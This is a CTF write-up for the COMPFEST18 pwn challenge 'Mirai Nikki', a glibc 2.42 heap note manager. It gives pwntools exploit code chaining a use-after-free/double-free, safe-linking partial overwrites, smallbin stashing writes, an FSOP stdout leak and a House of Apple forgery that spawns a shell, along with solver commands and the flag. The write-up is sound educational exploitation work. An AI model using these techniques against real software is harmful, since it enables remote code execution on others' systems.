# 未来日記 (Mirai Nikki)

**Category:** Pwn · **Points:** 100 (dynamic) · **Solves at capture:** 66 · **Flag:** `COMPFEST18{さぁ_E1n5_zW31_Dr3i_重なり合う_fdf0b744ee277fcc}`

---

## Challenge Description

A Yuno Gasai-themed note manager. You get seven diary slots, a menu, and the gentle promise that the future can be predicted — if you know where to look.

The binary ships with **Ubuntu glibc 2.42**, which has some allocator hardening changes that matter a lot for how the exploit is constructed.

---

## Initial Analysis

The program manages up to seven notes through a simple menu:

```c
char *nikkis[7];
int sizes[7];
```

```
[1] add
[2] delete
[3] edit
>>
```

`checksec` output:

```
RELRO:    Full RELRO
Canary:   Found
NX:       Enabled
PIE:      Enabled
SHSTK:    Enabled
IBT:      Enabled
```

All the usual protections. Full RELRO kills the GOT-overwrite path. PIE means we have no fixed code addresses. Stack canary means no simple stack smash. This points squarely at a heap attack.

Looking at the source, the four operations are:

- **add(idx, size):** `malloc(size)`, stores pointer and size in globals. Does **not** check whether the slot is already occupied.
- **delete(idx):** calls `free(nikkis[idx])` and... nothing else.
- **edit(idx):** calls `read(0, nikkis[idx], sizes[idx])`.
- **predict():** prints `((unsigned short)nikkis[0]) >> 12`.

There is no function that prints note contents. `stdout` is set unbuffered with `setvbuf(stdout, NULL, _IONBF, 0)`. No explicit leak of heap or libc addresses exists — so any leak has to come from something we corrupt.

---

## The Vulnerability / Core Concept

### Bug 1: Use-after-free and double-free

`delete` is missing one line:

```c
void delete() {
    // ...
    free(nikkis[idx]);
    // nikkis[idx] = NULL;  <-- never happens
}
```

After freeing, the pointer stays in the global array. `edit` will happily write through it, and `delete` will free the same chunk again. This gives us:

- **Use-after-free (UAF):** write into freed memory via `edit`.
- **Double-free:** free the same chunk twice without any allocations in between.
- **Stale size:** `sizes[idx]` is not cleared either, so our UAF writes can be as long as the original allocation.

### Bug 2: The "predict" oracle

```c
unsigned short secret = ((unsigned short)nikkis[0]) >> 12;
printf("TAKE THIS: %x\n", secret);
```

This prints the low four bits of `nikkis[0] >> 12`, which is the low nibble of `heap_ptr >> 12`. At first glance this looks almost useless, but it is exactly half the byte we need to poison tcache's safe-linked next pointer.

### Why safe-linking matters

glibc's **safe-linking** (introduced in glibc 2.32) scrambles tcache free-list pointers. A freed chunk at address `P` stores its next pointer as `P >> 12 XOR next`. This stops an attacker from simply writing a target address into a freed chunk and calling `malloc` — without knowing `P >> 12`, the decoding produces garbage.

The predict oracle leaks the low four bits of that key. The upper four bits of the relevant key byte remain unknown, giving us 16 possible values to try.

### Why the intended path avoids tcache for the main write primitive

Even with the key partially known, a tcache poison of `stdout` requires the full address, which we don't have until after the leak. Instead, the intended solve uses **smallbin tcache-stashing** — a glibc path where smallbin chunks being moved back into tcache perform a raw, unscrambled pointer write. Smallbin back-links (`bk` pointers) are not safe-linked, so a two-byte partial overwrite stays valid because the upper six bytes already point into libc.

### The full chain overview

1. **Bootstrap:** double-free one chunk and poison its tcache next pointer with a one-byte partial write using the oracle nibble. The second `malloc` returns the chunk's own header (`E = F - 0x10`). We now control `F`'s size field from `E`, giving us arbitrary size confusion.

2. **Smallbin stash write x2:** arrange chunks in two smallbins, partially overwrite their `bk` pointers to point near `stdout->_IO_write_base` and near `stdout->_flags`. Triggering `malloc` at the right size causes glibc's stash loop to write a libc arena pointer into each chosen stdout field.

3. **Force a libc arena dump through stdout:** the two writes together set `_IO_IS_APPENDING` in stdout's flags and move `_IO_write_base` backward into the arena. The next menu `printf` flushes about 2.7 KB of libc internals as if they were pending output — giving us both the heap base and libc base.

4. **House of Apple:** with exact addresses in hand, tcache-poison stdout a second time (now with the full XOR key), allocate the real `_IO_2_1_stdout_` object, and overwrite it with a forged FILE structure. The forged structure sends glibc's wide-character output path through a vtable entry pointing at `system`. The FILE object starts with `"  sh;"` so the call becomes `system("  sh;")`.

---

## Exploitation

### Stage 1: getting `E = F - 0x10`

The first user allocation lands at `heap + 0x310` (call it `F`). Its chunk header is at `heap + 0x300` (call it `E`).

```python
add(io, 0, 0x408)
disclosed = predict(io)      # low nibble of F >> 12

delete(io, 0)
edit(io, 0, b'\0' * 16)     # zero the tcache key so double-free check passes
delete(io, 0)               # tcache list now: F -> F

edit(io, 0, p8((boot_hi << 4) | disclosed))   # partial overwrite of encoded next ptr
add(io, 1, 0x408)           # returns F
add(io, 6, 0x408)           # returns E = F - 0x10  (the chunk header!)
```

`boot_hi` is the unknown nibble — 0 through 15. The intended solve includes a cheap oracle to verify the right guess early, before any of the expensive smallbin setup runs.

**The oracle trick:** temporarily forge `F` as a tiny `0x30` chunk, do a controlled allocation, and call `predict()` again. Only the correct `E/F` alias leaves the nibble unchanged — wrong guesses advance the allocation onto the next heap page and increment the result. This eliminates 15 out of 16 candidates cheaply.

Once we have `E`, editing note 6 writes directly into `F`'s chunk header, giving us a size-confusion primitive for any chunk size we want.

### Stage 2: smallbin tcache-stashing writes

The `prepare_stash(req, target_off, libc_nibble)` function sets up and arms a single write. At a high level:

1. Use the `E`/size-confusion trick to manufacture a tcache bin for size `req` that has a null root pointer but two available slots — the exact state that triggers the stashing code path.
2. Allocate three guard-separated chunks `A`, `B`, `C` of size `req`. Fill tcache, then free `A/B/C` directly into the smallbin (glibc 2.42 sends small freed chunks directly to smallbins when tcache is full, skipping the unsorted bin).
3. Drain the tcache fillers to restore the two available slots.
4. UAF-overwrite the low two bytes of `C->bk` to point to `target - 0x10`.

When `malloc(req)` is subsequently called, it finds the tcache root is null, falls back to the smallbin, takes the first chunk, and stashes the remaining two. During stash, glibc writes the smallbin's libc sentinel pointer into `*target`. Because `bk` is a raw pointer (not safe-linked), only the low two bytes need to change — the upper six bytes are already a valid libc arena address.

Two stashes are prepared and triggered in sequence:

```python
# Stash 1: write libc arena sentinel to stdout->_IO_write_base (+0x20)
prepare_stash(io, 0x90, stdout_off + 0x20, libc_nibble, first=True)

# Stash 2: write libc arena sentinel unaligned across stdout->_flags (-0x04)
prepare_stash(io, 0xb0, stdout_off - 4, libc_nibble)

add(io, 0, 0xb0)        # trigger: corrupt flags
blind_add(io, 2, 0x90)  # trigger: lower write_base, flush arena data
```

The unaligned write at `stdout - 4` is deliberate. A canonical `0x00007fXX...` libc pointer written four bytes before `_flags` causes its upper four bytes to land in the 32-bit flags field. The result is flags of the form `0x00007fXX` — which has `_IO_IS_APPENDING` set (bit 12 = `0x1000`). This bypasses the `lseek()` call that would otherwise silently swallow the leak on a socket/pipe.

The `libc_nibble` is the low four bits of `libc_base >> 12` — also a 1-in-16 guess. Success is detected by looking for valid-looking libc pointers in the received data.

### Stage 3: parsing the arena dump

The next `printf` call flushes everything between the forged `_IO_write_base` (now deep in the arena) and the original `_IO_write_ptr` (near the real stdout buffer). About 2.7 KB of libc arena memory arrives.

The arena block has a predictable structure after the bootstrap oracle runs — the first prepared `C` chunk header sits at a known offset from heap base, and the adjacent word is a known stdout-relative libc pointer:

```python
def parse_arena_leak(data):
    stdout_off = libc.sym['_IO_2_1_stdout_']
    for off in range(max(0, len(data) - 0x20)):
        heap_ptr = u64(data[off + 0x10:off + 0x18])
        libc_ptr = u64(data[off + 0x18:off + 0x20])
        heap = heap_ptr - 0x930
        libc_base = libc_ptr - (stdout_off + 0x10)
        if (heap & 0xfff) == 0 and (libc_base & 0x1fffff) == 0:
            if 0x500000000000 <= heap < 0x600000000000 and \
                    0x100000000000 <= libc_base < 0x800000000000:
                return off, heap, libc_base
    return None
```

On success, we have exact heap and libc bases. No `/proc/maps`, no format string, no printf leak — just the corrupted FILE object spilling glibc's own memory onto our socket.

### Stage 4: House of Apple — replacing stdout

With real addresses in hand, the final phase is more direct. We forge `F` as a `0x400` tcache chunk and double-free it:

```python
blind_edit(io, 6, p64(0) + p64(0x401))   # forge F's size via E
blind_delete(io, 1)
blind_edit(io, 1, b'\0' * 16)            # clear tcache key
blind_delete(io, 1)                       # F -> F in tcache
blind_edit(io, 1, p64(stdout ^ (f >> 12))) # full-address tcache poison
blind_add(io, 3, 0x3f0)                  # returns F
blind_add(io, 4, 0x3f0)                  # returns _IO_2_1_stdout_ !!
```

We use `F` itself as the fake `_IO_wide_data` structure (required fields sit beyond the first 16 bytes that tcache clobbers), then overwrite the real stdout object:

```python
fake_stdout = flat({
    0x00: b'  sh;\0\0\0',           # FILE starts with "  sh;" for system() arg
    0x20: p64(0),                   # _IO_write_base
    0x28: p64(1),                   # _IO_write_ptr
    0x88: p64(libc_base + 0x236790),# valid lock pointer
    0xa0: p64(f),                   # wide_data -> our fake wide struct in F
    0xc0: p32(0),
    0xd8: p64(libc_base + libc.sym['_IO_wfile_jumps'] - 0x20),
}, filler=b'\0', length=0xe0)
```

This is a **House of Apple** attack — we redirect glibc's wide-character vtable dispatch so that `_IO_wfile_overflow`'s `__doallocate` slot calls `system`. The FILE object is passed as the argument, and since its first bytes are `"  sh;"`, the call is effectively `system("  sh;")`.

After writing the fake stdout, we can no longer rely on prompts (stdout is corrupted), so we immediately fire the shell command blind:

```python
blind_edit(io, 4, fake_stdout)
io.sendline(b'echo __MIRAI_PWNED__; cat flag.txt')
```

### The two solve paths

**`solve_intended_local.py`** — the clean, intended chain. Uses `/proc/maps` only as a local oracle to pick the two nibble guesses (boot nibble and libc nibble). The leak and FSOP chain are fully blind. Run it with up to 256 attempts; each attempt is a fresh process:

```bash
PWNLIB_NOTERM=1 LOG=error python3 solve_intended_local.py COUNT=256
```

**`solve_intended_oracle.py`** — faster local regression of the same leak path. Reads maps once to pick both nibbles, skips the retry loop, verifies the chain end-to-end.

**`solve_remote_fast.py`** — the final remote solver. Connects to `REMOTE_HOST:5001`, cycles through bootstrap nibble guesses with the early oracle, guesses the libc nibble, and retries on bad FILE-flags layouts. It also handles the tricky I/O synchronization between `scanf` and `read` by padding edits to their exact stale size so no following command is accidentally consumed as note data:

```bash
PWNLIB_NOTERM=1 LOG=error python3 solve_remote_fast.py \
  COUNT=128 BOOT=0 LIBC=0 K=4 DIAG=1
```

---

## Key Commands / Payloads

**Bootstrap one-byte poison:**
```python
edit(io, 0, p8((boot_hi << 4) | disclosed))
```
Overwrites the safe-linked next pointer's low byte. Low nibble from `predict()`, high nibble guessed.

**Smallbin stashing arm:**
```python
bk_low = ((libc_page_nibble << 12) + target_off - 0x10) & 0xffff
edit(io, 4, b'X' * 8 + p16(bk_low))
```
Two-byte partial overwrite of `C->bk`, keeping the upper libc bytes intact.

**Final tcache poison (post-leak, full address):**
```python
blind_edit(io, 1, p64(stdout ^ (f >> 12)))
```
Now that we know both `f` and `stdout` exactly, the XOR key is fully constructible.

**House of Apple vtable redirect:**
```python
0xd8: p64(libc_base + libc.sym['_IO_wfile_jumps'] - 0x20)
```
Shifts the vtable pointer so `xsputn` dispatch lands on `_IO_wfile_overflow`, whose `__doallocate` slot in the wide vtable we control and point at `system`.

---

## Running It

The successful remote run printed:

```text
[+] arena leak @0x35: heap=0x5645b0067000, libc=0x7c714d610000
__MIRAI_PWNED__
COMPFEST18{さぁ_E1n5_zW31_Dr3i_重なり合う_fdf0b744ee277fcc}
```

The remote libc happened to be at a 64 KiB boundary (`0x7c714d610000`) rather than the more common 2 MiB alignment, making the libc page nibble `0`. The solver does not assume 2 MiB alignment — it treats the nibble as a guess and verifies.

To reproduce locally:

```bash
cd public
PWNLIB_NOTERM=1 LOG=error python3 solve_intended_local.py COUNT=256
```

---

## Flag

```
COMPFEST18{さぁ_E1n5_zW31_Dr3i_重なり合う_fdf0b744ee277fcc}
```

The flag mixes Japanese ("さぁ" = "well then", "重なり合う" = "overlapping") with German ("Ein, Zwei, Drei" = one, two, three) — a nod to the three stages that overlap in the exploit chain, and the Mirai Nikki theme of futures colliding.

---

## Key Takeaways

- **Null pointer after free is not cosmetic.** A single missing `nikkis[idx] = NULL` turned a safe program into a full heap-exploitation target. UAF + double-free + stale size all fall out of one omission.

- **The predict oracle looks useless but isn't.** Four bits of a heap address is enough to seed a partial safe-link overwrite. Combine that with bounded retries and you have a remote bootstrap with only 16 candidates.

- **Smallbin stashing is the right path when safe-linking blocks tcache poison.** Smallbin `bk` pointers are raw, so a two-byte partial overwrite into nearby libc memory is valid and survives allocator checks. This is only possible because glibc 2.42 sends freed small chunks directly to smallbins (skipping unsorted), which is a behavioral change from older glibc versions that breaks many older write-ups.

- **FILE corruption is a two-for-one.** The same stdout object that delivers the libc/heap leak is later replaced entirely to get code execution. FSOP is not just for RCE — it works as a leak primitive too, as long as you get `_IO_IS_APPENDING` set so glibc skips the `lseek` that would otherwise silence everything on a socket.

- **If your forged stdout looks right but prints nothing, check the seek path.** This was the most frustrating dead end in development. Menu bytes were landing in the forged libc buffer in memory, but nothing arrived on the tube. Root cause: `_IO_read_end != _IO_write_base` selected the `lseek` code path, which fails silently on a pipe/socket.

- **Mix of `scanf` and `read` makes blind I/O its own challenge.** Once stdout is corrupted, prompts disappear. Padding every edit to its exact stale size ensures no subsequent command gets accidentally consumed as note content.

- **Solving scripts:** `solve_intended_oracle.py` (fast local regression), `solve_intended_local.py` (blind local, no maps), `solve_remote_fast.py` (final remote solver), `solve_local.py` (simple map-assisted local proof).
